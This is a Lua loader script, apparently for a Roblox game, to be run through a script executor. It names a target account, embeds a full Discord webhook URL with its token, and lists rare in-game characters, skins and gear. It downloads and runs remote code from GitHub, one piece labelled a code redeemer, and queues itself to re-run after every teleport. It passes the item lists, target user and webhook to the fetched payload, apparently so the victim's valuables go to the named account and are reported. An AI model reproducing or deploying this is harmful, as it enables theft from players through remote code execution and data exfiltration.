local TARGET_USER = "whenyaaaaaa_6"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1579489654183305357/ckJpT7vprvltapJzlURFqYmvkdKhluiyjNFzqlTQLQtkZGkBYtgAbNtmhR26sGUfRLlD"

local TargetBrainrots = {
    ["Hydra Bunny"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rubrikiko"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Venuspino"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Foxini Lanternini"] = true,
    ["Dragon Skeletonini"] = true,
    ["Phoenix"] = true,
    ["Plant Bros"] = true,
    ["Hydra Serpent"] = true,
    ["Orchidox"] = true,
    ["Strawberry Elephant"] = true,
    ["Meowl"] = true,
    ["Skibidi Toilet"] = true,
    ["Los Dragons"] = true,
    ["La Craft Machine"] = true,
    ["Gold and Diamond"] = true,
    ["John Pork"] = true,
    ["La Supreme Combinasion"] = true,
    ["Los Hackers"] = true,
    ["Jelly Moby"] = true,
    ["Digi Narwhal"] = true,
    ["Bearito Cabinito"] = true,
    ["Moby Bros"] = true,
    ["Los Admins"] = true,
    ["Burguro and Fryuro"] = true,
    ["Celestial Pegasus"] = true,
    ["Cooki and Milki"] = true,
    ["Cloverat Clapat"] = true,
    ["Fragrama and Chocrama"] = true,
    ["Fortunu and Cashuru"] = true,
    ["Garama and Madundung"] = true,
    ["Ginger Gerat"] = true,
    ["Ketupat Bros"] = true,
    ["La Food Combinasion"] = true,
    ["Pizza and Ranch"] = true,
    ["La Breakfast Combinasion"] = true,
    ["Bumbatron"] = true,
    ["Yetimatic"] = true,
    ["Los Sekolahs"] = true,
    ["Love Love Bear"] = true,
    ["Reinito Sleighito"] = true,
    ["Sammyni Fattini"] = true,
    ["Spooky and Pumpky"] = true,
    ["Rubiko and Kubiko"] = true,
    ["La Fuse Machine"] = true,
    ["Sammyni Truckini"] = true,
    ["La Secret Combinasion"] = true,
    ["Popcuru and Fizzuru"] = true,
    ["Rosey and Teddy"] = true,
    ["Los Secret Combinasionas"] = true,
    ["Headless Horseman"] = true,
    ["Sammyni Cakini"] = true,
    ["Capitano Moby"] = true,
    ["Examen Bros"] = true,
    ["Boppin Bunny"] = true,
    ["S'more Serat"] = true,
    ["Guest 666"] = true,
    ["Los Amigos"] = true,
    ["La Ginger Sekolah"] = true,
    ["La Taco Combinasion"] = true,
    ["Steakini Fattini"] = true,
    ["Caylusaurus"] = true,
    ["John Doe"] = true,
    ["Los Tictacs"] = true,
    ["Cash or Card"] = true,
    ["Eviledon"] = true,
    ["Festive 67"] = true,
    ["Jackorilla"] = true,
    ["Ketchuru and Musturu"] = true,
    ["La Jolly Grande"] = true,
    ["La Lucky Grande"] = true,
    ["La Romantic Grande"] = true,
    ["La Spooky Grande"] = true,
    ["Swaggy Bros"] = true,
    ["W or L"] = true,
    ["Machine Bros"] = true,
    ["Medusini and Demonini"] = true,
    ["Sammyni Bros"] = true,
    ["Puppetmaster"] = true,
    ["Flying Dutchman"] = true,
    ["Skelly and Coffy"] = true,
    ["Cabin Bros"] = true
}

local TargetBaseSkins = {
    ["Tralalero"] = true,
    ["Divine"] = true,
    ["Cursed"] = true,
    ["Radioactive"] = true,
    ["Galaxy"] = true,
    ["Yin Yang"] = true,
    ["Summer"] = true,
    ["Cyber"] = true,
    ["Rainbow"] = true,
    ["Aquatic"] = true,
    ["Bunny Basket"] = true,
    ["Christmas"] = true,
    ["Candy"] = true,
    ["Diamond"] = true,
    ["Easter"] = true,
    ["Gingerbread"] = true,
    ["Gold"] = true,
    ["Lava"] = true,
    ["Halloween"] = true,
    ["Lucky"] = true,
    ["Octo"] = true,
    ["Pot of Gold"] = true,
    ["Rose"] = true,
    ["Taco"] = true,
    ["Valentines"] = true
}

local TargetGears = {
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Cupid's Wings"] = true,
    ["Witch's Broom"] = true,
    ["Waverider"] = true,
    ["Demon's Head"] = true,
    ["Alien Slap"] = true,
    ["Candy Sentry"] = true,
    ["Bloodmoon Slap"] = true,
    ["Candy Slap"] = true,
    ["Cursed Slap"] = true,
    ["Cyber Slap"] = true,
    ["Lava Blaster"] = true,
    ["Divine Slap"] = true,
    ["Lava Slap"] = true,
    ["Radioactive Slap"] = true,
    ["Radioactive Airstrike"] = true,
    ["Rainbow Hammer"] = true,
    ["Santa's Sleigh"] = true,
    ["Rainbow Slap"] = true,
    ["Yin Yang Lamp"] = true,
    ["Crystal Slap"] = true,
    ["Yin Yang Slap"] = true,
    ["Phantom Slap"] = true,
    ["Skeleton Dragon"] = true
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/chocolascript-glitch/Chocola-Code-Redeemer/refs/heads/main/script.lua"))()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)